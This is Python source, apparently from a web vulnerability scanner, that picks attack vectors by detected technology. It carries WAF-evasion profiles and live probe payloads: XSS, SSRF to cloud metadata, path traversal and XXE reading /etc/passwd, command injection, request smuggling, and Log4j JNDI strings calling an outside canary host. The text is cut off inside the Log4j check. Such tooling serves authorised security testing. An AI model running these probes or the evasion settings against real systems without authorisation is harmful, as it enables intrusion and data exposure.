"""
Adaptive Scanner — Intelligent scanning engine that adapts strategy based on target.

Capabilities:
  - Technology detection → attack vector mapping
  - WAF-specific payload adaptation
  - Dynamic scan depth adjustment
  - False positive learning / suppression
  - Scan state persistence & resume
  - Parallel task scheduling
  - Coverage tracking
  - Confidence-weighted findings
"""
import json
import logging
import tempfile
import time
from dataclasses import dataclass, field
from enum import Enum
from typing import Any, Optional

logger = logging.getLogger(__name__)


class ScanDepth(str, Enum):
    LIGHT = "light"        # Quick recon + top vulns
    STANDARD = "standard"  # Full recon + common attacks
    DEEP = "deep"          # Exhaustive + fuzzing + chain exploitation
    STEALTH = "stealth"    # Slow, evasive, minimal footprint


class ScanPhase(str, Enum):
    INIT = "init"
    RECON = "recon"
    FINGERPRINT = "fingerprint"
    VULNERABILITY_SCAN = "vuln_scan"
    EXPLOITATION = "exploitation"
    VERIFICATION = "verification"
    REPORTING = "reporting"
    COMPLETE = "complete"


@dataclass
class TechProfile:
    """Target technology profile."""
    web_server: str = ""
    language: str = ""
    framework: str = ""
    cms: str = ""
    database: str = ""
    waf: str = ""
    cdn: str = ""
    os: str = ""
    js_frameworks: list[str] = field(default_factory=list)
    custom_headers: dict = field(default_factory=dict)
    detected_at: float = field(default_factory=time.time)


@dataclass
class ScanState:
    """Persistent scan state for resume capability."""
    target: str = ""
    phase: ScanPhase = ScanPhase.INIT
    depth: ScanDepth = ScanDepth.STANDARD
    tech_profile: Optional[TechProfile] = None
    findings: list[dict] = field(default_factory=list)
    false_positives: list[str] = field(default_factory=list)
    completed_checks: list[str] = field(default_factory=list)
    pending_checks: list[str] = field(default_factory=list)
    coverage: dict = field(default_factory=dict)
    start_time: float = field(default_factory=time.time)
    elapsed_time: float = 0
    errors: list[str] = field(default_factory=list)
    config: dict = field(default_factory=dict)

    def to_dict(self) -> dict:
        return {
            "target": self.target,
            "phase": self.phase.value,
            "depth": self.depth.value,
            "finding_count": len(self.findings),
            "completed": len(self.completed_checks),
            "pending": len(self.pending_checks),
            "coverage": self.coverage,
            "elapsed": self.elapsed_time,
        }

    def save(self, path: str):
        """Save state to disk for resume (JSON, safe serialization)."""
        from dataclasses import asdict
        data = asdict(self)
        # Convert enums to string values
        data["phase"] = self.phase.value
        data["depth"] = self.depth.value
        with open(path, "w", encoding="utf-8") as f:
            json.dump(data, f, indent=2, default=str)
        logger.info(f"[AdaptiveScanner] State saved to {path}")

    @classmethod
    def load(cls, path: str) -> "ScanState":
        """Load state from disk (JSON)."""
        with open(path, "r", encoding="utf-8") as f:
            data = json.load(f)
        # Reconstruct enums
        data["phase"] = ScanPhase(data.get("phase", "init"))
        data["depth"] = ScanDepth(data.get("depth", "standard"))
        # Reconstruct TechProfile if present
        tp = data.get("tech_profile")
        if tp and isinstance(tp, dict):
            data["tech_profile"] = TechProfile(**tp)
        state = cls(**{k: v for k, v in data.items() if k in cls.__dataclass_fields__})
        logger.info(f"[AdaptiveScanner] State loaded from {path}")
        return state


# Technology → Attack vector mapping
TECH_ATTACK_MAP = {
    # Web servers
    "apache": ["apache_cve", "htaccess_bypass", "mod_status", "server_status"],
    "nginx": ["nginx_alias_traversal", "nginx_off_by_slash", "nginx_merge_slashes"],
    "iis": ["iis_shortname", "iis_tilde", "web_config", "asp_tricks"],
    "tomcat": ["tomcat_manager", "tomcat_host_manager", "tomcat_cve", "war_upload"],

    # Languages
    "php": ["lfi", "rfi", "type_juggling", "deserialization", "php_info"],
    "java": ["deserialization", "jndi_injection", "log4j", "spring_actuator"],
    "python": ["ssti", "pickle_deserialization", "django_debug", "flask_debug"],
    "node": ["prototype_pollution", "nosql_injection", "ssrf", "command_injection"],
    "ruby": ["deserialization", "erb_ssti", "mass_assignment", "rce_via_send"],
    "dotnet": ["viewstate_deserialization", "padding_oracle", "web_config_disclosure"],

    # Frameworks
    "django": ["django_debug_toolbar", "ssti", "admin_bruteforce", "idor"],
    "flask": ["flask_debug", "ssti_jinja2", "ssrf"],
    "spring": ["spring_actuator", "spring4shell", "spring_cloud_gateway_rce"],
    "laravel": ["laravel_debug", "laravel_env", "laravel_deserialization"],
    "rails": ["rails_secret_key", "rails_cve", "mass_assignment"],
    "express": ["prototype_pollution", "nosql_injection", "path_traversal"],
    "nextjs": ["nextjs_ssr_ssrf", "api_route_exposure", "source_map", "middleware_bypass", "cache_poisoning"],
    "nuxtjs": ["nuxt_ssr_ssrf", "api_route_exposure", "source_map", "nitro_traversal"],
    "remix": ["loader_ssrf", "action_csrf", "route_enumeration"],
    "svelte": ["sveltekit_ssrf", "endpoint_exposure", "source_map"],
    "angular_universal": ["ssr_ssrf", "template_injection", "source_map"],
    "wordpress": ["wp_scan", "plugin_vulns", "xmlrpc_abuse", "user_enumeration"],
    "drupal": ["drupalgeddon", "drupal_cve", "rce"],
    "joomla": ["joomla_cve", "com_fields_sqli", "user_registration"],

    # Modern infrastructure
    "kubernetes": ["k8s_api_exposed", "etcd_exposed", "kubelet_exposed", "service_account_abuse"],
    "docker": ["docker_socket_exposed", "docker_api_exposed", "container_escape"],
    "serverless": ["lambda_event_injection", "cold_start_abuse", "env_disclosure"],
    "graphql": ["introspection_enabled", "batching_attack", "depth_limit_bypass", "field_suggestion"],
    "grpc": ["reflection_enabled", "unauth_methods", "proto_enumeration"],
    "websocket": ["ws_origin_bypass", "ws_injection", "cswsh"],

    # Databases
    "mysql": ["sqli_union", "sqli_blind", "sqli_time_based", "udf_injection"],
    "postgresql": ["sqli_stacked", "sqli_copy", "large_object_read"],
    "mssql": ["sqli_stacked", "xp_cmdshell", "linked_server"],
    "mongodb": ["nosql_injection", "mongodb_exposed"],
    "redis": ["redis_unauthenticated", "redis_rce"],
    "elasticsearch": ["elasticsearch_exposed", "elasticsearch_rce"],

    # WAF-aware payloads
    "cloudflare": ["cf_bypass_origin", "cf_bypass_headers"],
    "akamai": ["akamai_bypass", "akamai_debug_headers"],
    "aws_waf": ["aws_waf_bypass"],
    "modsecurity": ["modsec_bypass", "modsec_paranoia_level"],
}

# WAF-specific evasion configurations
WAF_EVASION = {
    "cloudflare": {
        "delay_ms": 2000,
        "user_agent_rotate": True,
        "encoding": "double_url_encode",
        "case_variation": True,
        "chunked_transfer": True,
    },
    "akamai": {
        "delay_ms": 3000,
        "user_agent_rotate": True,
        "encoding": "unicode_normalization",
        "pragma_no_cache": True,
    },
    "aws_waf": {
        "delay_ms": 1500,
        "encoding": "url_encode",
        "json_content_type": True,
    },
    "modsecurity": {
        "delay_ms": 1000,
        "encoding": "multipart",
        "comment_injection": True,
    },
    "imperva": {
        "delay_ms": 3000,
        "ip_rotation": True,
        "encoding": "double_url_encode",
    },
}


class AdaptiveScanner:
    """
    Intelligent scanning engine that adapts based on target technology.

    Usage:
        scanner = AdaptiveScanner()
        state = await scanner.scan("https://target.com", depth=ScanDepth.STANDARD)
        print(state.findings)

        # Resume interrupted scan:
        state = ScanState.load("scan_state.pkl")
        state = await scanner.resume(state)
    """

    def __init__(self, tools=None, ai_provider=None):
        """
        Args:
            tools: dict of tool_name → BaseTool instances
            ai_provider: AI provider for intelligent decision making
        """
        self._tools = tools or {}
        self._ai = ai_provider
        self._fp_patterns: list[str] = []  # Learned false positive patterns
        self._scan_history: list[dict] = []

    async def scan(self, target: str, depth: ScanDepth = ScanDepth.STANDARD,
                   config: Optional[dict] = None) -> ScanState:
        """
        Run adaptive scan against target.
        """
        state = ScanState(
            target=target,
            depth=depth,
            config=config or {},
        )

        try:
            # Phase 1: Fingerprint
            state.phase = ScanPhase.FINGERPRINT
            state.tech_profile = await self._fingerprint(target, state)

            # Phase 2: Plan attack vectors based on tech profile
            attack_plan = self._plan_attacks(state)
            state.pending_checks = [a["id"] for a in attack_plan]

            # Phase 3: Execute attack vectors
            state.phase = ScanPhase.VULNERABILITY_SCAN
            for attack in attack_plan:
                if attack["id"] in state.completed_checks:
                    continue

                try:
                    findings = await self._execute_check(attack, state)
                    for finding in findings:
                        if not self._is_false_positive(finding):
                            state.findings.append(finding)
                        else:
                            state.false_positives.append(finding.get("id", ""))
                except Exception as e:
                    state.errors.append(f"{attack['id']}: {e}")
                    logger.warning(f"[AdaptiveScanner] Check {attack['id']} failed: {e}")

                state.completed_checks.append(attack["id"])
                state.coverage = self._calculate_coverage(state)

                # Adaptive depth adjustment
                if self._should_go_deeper(state):
                    deeper_attacks = self._expand_attacks(state)
                    state.pending_checks.extend([a["id"] for a in deeper_attacks])
                    attack_plan.extend(deeper_attacks)

            # Phase 4: Verification
            state.phase = ScanPhase.VERIFICATION
            state.findings = await self._verify_findings(state)

            state.phase = ScanPhase.COMPLETE

        except Exception as e:
            logger.error(f"[AdaptiveScanner] Scan error: {e}")
            state.errors.append(str(e))

        state.elapsed_time = time.time() - state.start_time
        self._scan_history.append(state.to_dict())

        return state

    async def resume(self, state: ScanState) -> ScanState:
        """Resume a previously interrupted scan."""
        logger.info(f"[AdaptiveScanner] Resuming scan — {len(state.pending_checks)} checks remaining")
        # Re-run from where we left off
        state.start_time = time.time() - state.elapsed_time  # Adjust for continuation

        remaining = [c for c in state.pending_checks if c not in state.completed_checks]
        for check_id in remaining:
            attack = {"id": check_id, "type": check_id.split("_")[0], "priority": 5}
            try:
                findings = await self._execute_check(attack, state)
                for finding in findings:
                    if not self._is_false_positive(finding):
                        state.findings.append(finding)
            except Exception as e:
                state.errors.append(f"{check_id}: {e}")

            state.completed_checks.append(check_id)

        state.phase = ScanPhase.COMPLETE
        state.elapsed_time = time.time() - state.start_time
        return state

    async def _fingerprint(self, target: str, state: ScanState) -> TechProfile:
        """Fingerprint target technology stack."""
        profile = TechProfile()

        # Use whatweb or curl to detect technologies
        if "whatweb" in self._tools:
            result = self._tools["whatweb"]._run_command(
                ["whatweb", "-q", "--color=never", target], timeout=30,
            )
            if result.success:
                self._parse_whatweb(result.stdout, profile)

        # HTTP header analysis
        if "curl" in self._tools or True:
            from agenticscanner.tools.base import BaseTool
            tool = BaseTool()
            tool.binary_name = "curl"
            tool.name = "curl"

            result = tool._run_command(
                ["curl", "-s", "-D", "-", "-o", "/dev/null", target], timeout=15,
            )
            if result.success:
                self._parse_headers(result.stdout, profile)

        return profile

    def _plan_attacks(self, state: ScanState) -> list[dict]:
        """Generate attack plan based on technology profile."""
        attacks = []
        profile = state.tech_profile or TechProfile()
        depth = state.depth
        seen_ids = set()

        # Map detected technologies to attack vectors
        tech_items = [
            profile.web_server, profile.language, profile.framework,
            profile.cms, profile.database, profile.waf,
        ]

        for tech in tech_items:
            if not tech:
                continue
            tech_lower = tech.lower()
            for key, vectors in TECH_ATTACK_MAP.items():
                if key in tech_lower:
                    for vector in vectors:
                        attack_id = f"{key}_{vector}"
                        if attack_id not in seen_ids:
                            attacks.append({
                                "id": attack_id,
                                "type": vector,
                                "technology": key,
                                "priority": self._get_priority(vector, depth),
                            })
                            seen_ids.add(attack_id)

        # Always include common checks
        common_checks = [
            {"id": "common_sqli", "type": "sqli", "technology": "generic", "priority": 1},
            {"id": "common_xss", "type": "xss", "technology": "generic", "priority": 2},
            {"id": "common_ssrf", "type": "ssrf", "technology": "generic", "priority": 3},
            {"id": "common_lfi", "type": "lfi", "technology": "generic", "priority": 3},
            {"id": "common_cors", "type": "cors", "technology": "generic", "priority": 4},
            {"id": "common_headers", "type": "security_headers", "technology": "generic", "priority": 5},
        ]

        if depth in (ScanDepth.STANDARD, ScanDepth.DEEP):
            common_checks.extend([
                {"id": "common_ssti", "type": "ssti", "technology": "generic", "priority": 3},
                {"id": "common_xxe", "type": "xxe", "technology": "generic", "priority": 4},
                {"id": "common_open_redirect", "type": "open_redirect", "technology": "generic", "priority": 5},
            ])

        if depth == ScanDepth.DEEP:
            common_checks.extend([
                {"id": "common_deserialization", "type": "deserialization", "technology": "generic", "priority": 4},
                {"id": "common_race_condition", "type": "race_condition", "technology": "generic", "priority": 5},
                {"id": "common_cache_poisoning", "type": "cache_poisoning", "technology": "generic", "priority": 5},
                {"id": "common_request_smuggling", "type": "request_smuggling", "technology": "generic", "priority": 5},
            ])

        for check in common_checks:
            if check["id"] not in seen_ids:
                attacks.append(check)
                seen_ids.add(check["id"])

        # Sort by priority
        attacks.sort(key=lambda a: a["priority"])

        # Apply WAF evasion if detected
        if profile.waf:
            waf_config = WAF_EVASION.get(profile.waf.lower(), {})
            for attack in attacks:
                attack["evasion"] = waf_config

        logger.info(f"[AdaptiveScanner] Planned {len(attacks)} attack vectors")
        return attacks

    async def _execute_check(self, attack: dict, state: ScanState) -> list[dict]:
        """Execute a single security check by dispatching to appropriate tools."""
        attack_type = attack.get("type", "")
        target = state.target
        evasion = attack.get("evasion", {})
        findings = []

        # Apply WAF evasion delay if configured
        delay_ms = evasion.get("delay_ms", 0)
        if delay_ms:
            import asyncio
            await asyncio.sleep(delay_ms / 1000.0)

        try:
            if attack_type in ("sqli", "sqli_union", "sqli_blind", "sqli_time_based", "sqli_stacked", "nosql_injection"):
                findings = await self._check_injection(attack_type, target, state)
            elif attack_type in ("xss",):
                findings = await self._check_xss(target, state)
            elif attack_type in ("ssrf", "ssrf_cloud_metadata"):
                findings = await self._check_ssrf(target, state)
            elif attack_type in ("ssti", "ssti_jinja2", "erb_ssti"):
                findings = await self._check_ssti(target, state)
            elif attack_type in ("lfi", "rfi", "lfi_to_rce"):
                findings = await self._check_lfi(target, state)
            elif attack_type in ("xxe",):
                findings = await self._check_xxe(target, state)
            elif attack_type in ("cors",):
                findings = await self._check_cors(target, state)
            elif attack_type in ("security_headers",):
                findings = await self._check_headers(target, state)
            elif attack_type in ("open_redirect",):
                findings = await self._check_open_redirect(target, state)
            elif attack_type in ("deserialization", "pickle_deserialization", "viewstate_deserialization"):
                findings = await self._check_deserialization(target, state)
            elif attack_type in ("command_injection", "rce", "rce_via_send"):
                findings = await self._check_command_injection(target, state)
            elif attack_type in ("prototype_pollution",):
                findings = await self._check_prototype_pollution(target, state)
            elif attack_type in ("race_condition",):
                findings = await self._check_race_condition(target, state)
            elif attack_type in ("cache_poisoning",):
                findings = await self._check_cache_poisoning(target, state)
            elif attack_type in ("request_smuggling",):
                findings = await self._check_request_smuggling(target, state)
            elif attack_type in ("wp_scan", "plugin_vulns", "xmlrpc_abuse", "user_enumeration"):
                findings = await self._check_wordpress(attack_type, target, state)
            elif attack_type in ("tomcat_manager", "tomcat_cve", "war_upload"):
                findings = await self._check_tomcat(attack_type, target, state)
            elif attack_type in ("spring_actuator", "spring4shell"):
                findings = await self._check_spring(attack_type, target, state)
            elif attack_type in ("django_debug_toolbar", "django_debug", "flask_debug"):
                findings = await self._check_debug_endpoints(attack_type, target, state)
            elif attack_type in ("log4j", "jndi_injection"):
                findings = await self._check_log4j(target, state)
            elif attack_type in ("sqli_deep",):
                findings = await self._check_deep_sqli(attack, target, state)
            else:
                # Generic: try nuclei templates if available
                findings = await self._check_nuclei_generic(attack_type, target, state)
        except Exception as e:
            logger.warning(f"[AdaptiveScanner] Check {attack_type} error: {e}")

        return findings

    # ── Tool dispatch helpers ──────────────────────────────────────────

    def _get_tool(self, name: str):
        """Get tool instance from registry or create ad-hoc BaseTool."""
        if name in self._tools:
            return self._tools[name]
        from agenticscanner.tools.base import BaseTool
        tool = BaseTool()
        tool.binary_name = name
        tool.name = name
        return tool

    def _make_finding(self, category: str, title: str, severity: str,
                      url: str, evidence: str, confidence: int = 80) -> dict:
        """Create a standardized finding dict."""
        import hashlib, time as _t
        fid = hashlib.md5(f"{category}:{url}:{title}".encode()).hexdigest()[:12]
        return {
            "id": fid,
            "category": category,
            "type": category,
            "title": title,
            "severity": severity,
            "url": url,
            "evidence": evidence[:2000],
            "confidence": confidence,
            "verified": False,
            "timestamp": _t.time(),
        }

    async def _check_injection(self, attack_type: str, target: str, state: ScanState) -> list[dict]:
        tool = self._get_tool("sqlmap")
        result = await tool._run_command_async(
            ["sqlmap", "-u", target, "--batch", "--level=3", "--risk=2",
             "--threads=4", "--timeout=15", "--smart", f"--output-dir={tempfile.gettempdir()}/sqlmap_out"],
            timeout=120,
        )
        findings = []
        if result.success and any(k in result.stdout.lower() for k in
                                  ["injectable", "parameter", "payload", "type:"]):
            findings.append(self._make_finding(
                "sqli", f"SQL Injection — {target}", "critical",
                target, result.stdout[:1500], 90
            ))
        return findings

    async def _check_xss(self, target: str, state: ScanState) -> list[dict]:
        tool = self._get_tool("curl")
        payloads = [
            '<script>alert(1)</script>',
            '"><img src=x onerror=alert(1)>',
            "'-alert(1)-'",
            '{{7*7}}',
        ]
        findings = []
        import urllib.parse
        for payload in payloads:
            sep = "&" if "?" in target else "?"
            test_url = f"{target}{sep}q={urllib.parse.quote(payload)}"
            result = await tool._run_command_async(
                ["curl", "-s", "-k", "-L", "--max-time", "10", test_url], timeout=15,
            )
            if result.success and payload in result.stdout:
                findings.append(self._make_finding(
                    "xss", f"Reflected XSS — {target}", "high",
                    test_url, f"Payload reflected: {payload}", 75
                ))
                break
        return findings

    async def _check_ssrf(self, target: str, state: ScanState) -> list[dict]:
        tool = self._get_tool("curl")
        metadata_urls = [
            "http://169.254.169.254/latest/meta-data/",
            "http://metadata.google.internal/computeMetadata/v1/",
            "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
        ]
        findings = []
        import urllib.parse
        for meta in metadata_urls:
            sep = "&" if "?" in target else "?"
            test_url = f"{target}{sep}url={urllib.parse.quote(meta)}"
            result = await tool._run_command_async(
                ["curl", "-s", "-k", "--max-time", "10", test_url], timeout=15,
            )
            if result.success and any(k in result.stdout.lower() for k in
                                      ["ami-id", "instance-id", "accesskeyid", "computemetadata"]):
                findings.append(self._make_finding(
                    "ssrf", f"SSRF to Cloud Metadata — {target}", "critical",
                    test_url, result.stdout[:500], 90
                ))
                break
        return findings

    async def _check_ssti(self, target: str, state: ScanState) -> list[dict]:
        tool = self._get_tool("curl")
        # Use uncommon math to avoid false positives
        payloads = [
            ("{{1337*7331}}", "9801447"),
            ("${1337*7331}", "9801447"),
            ("<%= 1337*7331 %>", "9801447"),
            ("#{1337*7331}", "9801447"),
        ]
        findings = []
        import urllib.parse
        for payload, expected in payloads:
            sep = "&" if "?" in target else "?"
            test_url = f"{target}{sep}q={urllib.parse.quote(payload)}"
            result = await tool._run_command_async(
                ["curl", "-s", "-k", "--max-time", "10", test_url], timeout=15,
            )
            if result.success and expected in result.stdout:
                findings.append(self._make_finding(
                    "ssti", f"Server-Side Template Injection — {target}", "critical",
                    test_url, f"Expression {payload} evaluated to {expected}", 95
                ))
                break
        return findings

    async def _check_lfi(self, target: str, state: ScanState) -> list[dict]:
        tool = self._get_tool("curl")
        traversals = [
            ("....//....//....//etc/passwd", "root:"),
            ("..%2f..%2f..%2fetc/passwd", "root:"),
            ("....//....//....//windows/win.ini", "[fonts]"),
        ]
        findings = []
        import urllib.parse
        for path, indicator in traversals:
            sep = "&" if "?" in target else "?"
            test_url = f"{target}{sep}file={urllib.parse.quote(path)}"
            result = await tool._run_command_async(
                ["curl", "-s", "-k", "--max-time", "10", test_url], timeout=15,
            )
            if result.success and indicator in result.stdout:
                findings.append(self._make_finding(
                    "lfi", f"Local File Inclusion — {target}", "high",
                    test_url, result.stdout[:500], 90
                ))
                break
        return findings

    async def _check_xxe(self, target: str, state: ScanState) -> list[dict]:
        tool = self._get_tool("curl")
        xxe_payload = '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>'
        result = await tool._run_command_async(
            ["curl", "-s", "-k", "--max-time", "10", "-X", "POST",
             "-H", "Content-Type: application/xml", "-d", xxe_payload, target],
            timeout=15,
        )
        findings = []
        if result.success and "root:" in result.stdout:
            findings.append(self._make_finding(
                "xxe", f"XML External Entity Injection — {target}", "critical",
                target, result.stdout[:500], 90
            ))
        return findings

    async def _check_cors(self, target: str, state: ScanState) -> list[dict]:
        tool = self._get_tool("curl")
        origins = ["https://evil.com", "null", f"https://{target}.evil.com"]
        findings = []
        for origin in origins:
            result = await tool._run_command_async(
                ["curl", "-s", "-k", "-D", "-", "-o", "/dev/null",
                 "-H", f"Origin: {origin}", target],
                timeout=15,
            )
            if result.success:
                headers_lower = result.stdout.lower()
                if "access-control-allow-origin" in headers_lower:
                    if origin.lower() in headers_lower and "access-control-allow-credentials: true" in headers_lower:
                        findings.append(self._make_finding(
                            "cors", f"CORS Misconfiguration — {target}", "high",
                            target, f"Origin {origin} reflected with credentials", 85
                        ))
                        break
        return findings

    async def _check_headers(self, target: str, state: ScanState) -> list[dict]:
        tool = self._get_tool("curl")
        result = await tool._run_command_async(
            ["curl", "-s", "-k", "-D", "-", "-o", "/dev/null", target], timeout=15,
        )
        findings = []
        if result.success:
            h = result.stdout.lower()
            missing = []
            if "strict-transport-security" not in h:
                missing.append("Strict-Transport-Security")
            if "x-content-type-options" not in h:
                missing.append("X-Content-Type-Options")
            if "x-frame-options" not in h:
                missing.append("X-Frame-Options")
            if "content-security-policy" not in h:
                missing.append("Content-Security-Policy")
            if missing:
                findings.append(self._make_finding(
                    "security_headers", f"Missing Security Headers — {target}", "low",
                    target, f"Missing headers: {', '.join(missing)}", 95
                ))
        return findings

    async def _check_open_redirect(self, target: str, state: ScanState) -> list[dict]:
        tool = self._get_tool("curl")
        payloads = ["https://evil.com", "//evil.com", "/\\evil.com", "https:evil.com"]
        params = ["url", "redirect", "next", "return", "returnUrl", "goto", "redirect_uri"]
        findings = []
        import urllib.parse
        for param in params:
            for payload in payloads:
                sep = "&" if "?" in target else "?"
                test_url = f"{target}{sep}{param}={urllib.parse.quote(payload)}"
                result = await tool._run_command_async(
                    ["curl", "-s", "-k", "-D", "-", "-o", "/dev/null",
                     "--max-time", "10", "-L", "--max-redirs", "3", test_url],
                    timeout=15,
                )
                if result.success and "evil.com" in result.stdout.lower():
                    findings.append(self._make_finding(
                        "open_redirect", f"Open Redirect via {param} — {target}", "medium",
                        test_url, f"Redirected to evil.com via param {param}", 80
                    ))
                    return findings
        return findings

    async def _check_deserialization(self, target: str, state: ScanState) -> list[dict]:
        tool = self._get_tool("curl")
        # Test Java deserialization via common endpoints
        deser_endpoints = ["/invoker/readonly", "/jmx-console/", "/.faces"]
        findings = []
        from urllib.parse import urljoin
        for ep in deser_endpoints:
            url = urljoin(target, ep)
            result = await tool._run_command_async(
                ["curl", "-s", "-k", "-D", "-", "--max-time", "10", url], timeout=15,
            )
            if result.success and result.return_code == 0:
                status_line = result.stdout.split("\n")[0] if result.stdout else ""
                if "200" in status_line or "500" in status_line:
                    findings.append(self._make_finding(
                        "deserialization", f"Deserialization endpoint exposed — {ep}", "high",
                        url, f"Endpoint {ep} is accessible: {status_line}", 60
                    ))
        return findings

    async def _check_command_injection(self, target: str, state: ScanState) -> list[dict]:
        tool = self._get_tool("curl")
        import urllib.parse, time as _t
        # Time-based detection
        baseline_start = _t.time()
        await tool._run_command_async(["curl", "-s", "-k", "--max-time", "10", target], timeout=15)
        baseline = _t.time() - baseline_start

        sleep_time = max(5, int(baseline * 3) + 3)
        payloads = [f";sleep {sleep_time}", f"|sleep {sleep_time}", f"`sleep {sleep_time}`"]
        findings = []
        for payload in payloads:
            sep = "&" if "?" in target else "?"
            test_url = f"{target}{sep}cmd={urllib.parse.quote(payload)}"
            start = _t.time()
            result = await tool._run_command_async(
                ["curl", "-s", "-k", f"--max-time", str(sleep_time + 10), test_url],
                timeout=sleep_time + 15,
            )
            elapsed = _t.time() - start
            if elapsed >= sleep_time * 0.8:
                findings.append(self._make_finding(
                    "rce", f"Command Injection — {target}", "critical",
                    test_url, f"Time-based: slept {elapsed:.1f}s (expected {sleep_time}s)", 85
                ))
                break
        return findings

    async def _check_prototype_pollution(self, target: str, state: ScanState) -> list[dict]:
        tool = self._get_tool("curl")
        payloads = [
            '{"__proto__":{"polluted":"true"}}',
            '{"constructor":{"prototype":{"polluted":"true"}}}',
        ]
        findings = []
        for payload in payloads:
            result = await tool._run_command_async(
                ["curl", "-s", "-k", "--max-time", "10", "-X", "POST",
                 "-H", "Content-Type: application/json", "-d", payload, target],
                timeout=15,
            )
            if result.success and "polluted" in result.stdout:
                findings.append(self._make_finding(
                    "prototype_pollution", f"Prototype Pollution — {target}", "high",
                    target, f"Payload: {payload}", 70
                ))
                break
        return findings

    async def _check_race_condition(self, target: str, state: ScanState) -> list[dict]:
        """Detect race conditions via parallel requests."""
        tool = self._get_tool("curl")
        # Send parallel requests to detect TOCTOU / double-spend
        import asyncio
        tasks = [
            tool._run_command_async(
                ["curl", "-s", "-k", "--max-time", "10", "-X", "POST", target],
                timeout=15,
            ) for _ in range(10)
        ]
        results = await asyncio.gather(*tasks, return_exceptions=True)
        # Check if any response indicates race (different responses, unexpected success)
        bodies = [r.stdout for r in results if isinstance(r, type(results[0])) and hasattr(r, 'stdout')]
        unique_bodies = set(b[:200] for b in bodies if b)
        findings = []
        if len(unique_bodies) > 2:
            findings.append(self._make_finding(
                "race_condition", f"Potential Race Condition — {target}", "medium",
                target, f"{len(unique_bodies)} distinct responses from {len(tasks)} parallel requests", 50
            ))
        return findings

    async def _check_cache_poisoning(self, target: str, state: ScanState) -> list[dict]:
        tool = self._get_tool("curl")
        # Test unkeyed headers for cache poisoning
        poison_headers = [
            ("X-Forwarded-Host", "evil.com"),
            ("X-Forwarded-Scheme", "nothttps"),
            ("X-Original-URL", "/admin"),
            ("X-Rewrite-URL", "/admin"),
        ]
        findings = []
        import random, string
        cb = ''.join(random.choices(string.ascii_lowercase, k=8))
        for header, value in poison_headers:
            result = await tool._run_command_async(
                ["curl", "-s", "-k", "--max-time", "10",
                 "-H", f"{header}: {value}",
                 f"{target}?cachebust={cb}"],
                timeout=15,
            )
            if result.success and value in result.stdout:
                findings.append(self._make_finding(
                    "cache_poisoning", f"Cache Poisoning via {header} — {target}", "high",
                    target, f"Header {header}:{value} reflected in response", 70
                ))
                break
        return findings

    async def _check_request_smuggling(self, target: str, state: ScanState) -> list[dict]:
        tool = self._get_tool("curl")
        # CL.TE detection via timing
        import time as _t
        smuggle_payload = (
            "POST / HTTP/1.1\r\n"
            f"Host: {target.split('//')[1].split('/')[0] if '//' in target else target}\r\n"
            "Content-Length: 4\r\n"
            "Transfer-Encoding: chunked\r\n\r\n"
            "1\r\nZ\r\n0\r\n\r\n"
        )
        # Test with both CL and TE headers
        start = _t.time()
        result = await tool._run_command_async(
            ["curl", "-s", "-k", "--max-time", "15", "-X", "POST",
             "-H", "Transfer-Encoding: chunked",
             "-H", "Content-Length: 6", "-d", "0\r\n\r\nG",
             target],
            timeout=20,
        )
        elapsed = _t.time() - start
        findings = []
        if elapsed > 10 or (result.success and "400" not in result.stdout[:20]):
            findings.append(self._make_finding(
                "request_smuggling", f"Potential HTTP Request Smuggling — {target}", "high",
                target, f"CL.TE test: {elapsed:.1f}s response time", 45
            ))
        return findings

    async def _check_wordpress(self, attack_type: str, target: str, state: ScanState) -> list[dict]:
        tool = self._get_tool("wpscan")
        result = await tool._run_command_async(
            ["wpscan", "--url", target, "--no-banner", "--random-user-agent",
             "--enumerate", "vp,vt,u1-5", "--format", "cli"],
            timeout=180,
        )
        findings = []
        if result.success:
            for line in result.stdout.split("\n"):
                line_lower = line.lower()
                if any(k in line_lower for k in ["[!]", "vulnerability", "cve-"]):
                    findings.append(self._make_finding(
                        "wordpress", f"WordPress Vulnerability — {target}", "high",
                        target, line.strip(), 75
                    ))
        return findings

    async def _check_tomcat(self, attack_type: str, target: str, state: ScanState) -> list[dict]:
        tool = self._get_tool("curl")
        endpoints = ["/manager/html", "/host-manager/html", "/status"]
        findings = []
        from urllib.parse import urljoin
        for ep in endpoints:
            url = urljoin(target, ep)
            result = await tool._run_command_async(
                ["curl", "-s", "-k", "-D", "-", "--max-time", "10", url], timeout=15,
            )
            if result.success and ("401" in result.stdout[:50] or "tomcat" in result.stdout.lower()):
                findings.append(self._make_finding(
                    "tomcat_exposure", f"Tomcat Manager Exposed — {ep}", "high",
                    url, result.stdout[:300], 80
                ))
        return findings

    async def _check_spring(self, attack_type: str, target: str, state: ScanState) -> list[dict]:
        tool = self._get_tool("curl")
        actuator_endpoints = ["/actuator", "/actuator/env", "/actuator/health",
                              "/actuator/configprops", "/actuator/heapdump", "/env", "/trace"]
        findings = []
        from urllib.parse import urljoin
        for ep in actuator_endpoints:
            url = urljoin(target, ep)
            result = await tool._run_command_async(
                ["curl", "-s", "-k", "--max-time", "10", url], timeout=15,
            )
            if result.success and any(k in result.stdout for k in ['"status"', '"beans"', '"propertySources"', '"activeProfiles"']):
                sev = "critical" if "heapdump" in ep or "env" in ep else "high"
                findings.append(self._make_finding(
                    "spring_actuator", f"Spring Actuator Exposed — {ep}", sev,
                    url, result.stdout[:500], 90
                ))
        return findings

    async def _check_debug_endpoints(self, attack_type: str, target: str, state: ScanState) -> list[dict]:
        tool = self._get_tool("curl")
        debug_paths = {
            "django_debug": ["/__debug__/", "/admin/"],
            "flask_debug": ["/console", "/console/"],
            "laravel_debug": ["/_debugbar/", "/telescope/"],
        }
        paths = debug_paths.get(attack_type, ["/__debug__/", "/console"])
        findings = []
        from urllib.parse import urljoin
        for path in paths:
            url = urljoin(target, path)
            result = await tool._run_command_async(
                ["curl", "-s", "-k", "--max-time", "10", url], timeout=15,
            )
            if result.success and any(k in result.stdout.lower() for k in
                                      ["debugtoolbar", "werkzeug", "debugbar", "traceback", "console"]):
                findings.append(self._make_finding(
                    "debug_exposure", f"Debug Endpoint Exposed — {path}", "critical",
                    url, result.stdout[:500], 85
                ))
        return findings

    async def _check_log4j(self, target: str, state: ScanState) -> list[dict]:
        tool = self._get_tool("curl")
        import random, string
        canary = ''.join(random.choices(string.ascii_lowercase, k=10))
        jndi_payloads = [
            f"${{jndi:ldap://{canary}.dns.log/a}}",
            f"${{${{lower:j}}ndi:${{lower:l}}dap://{canary}.dns.log/a}}",
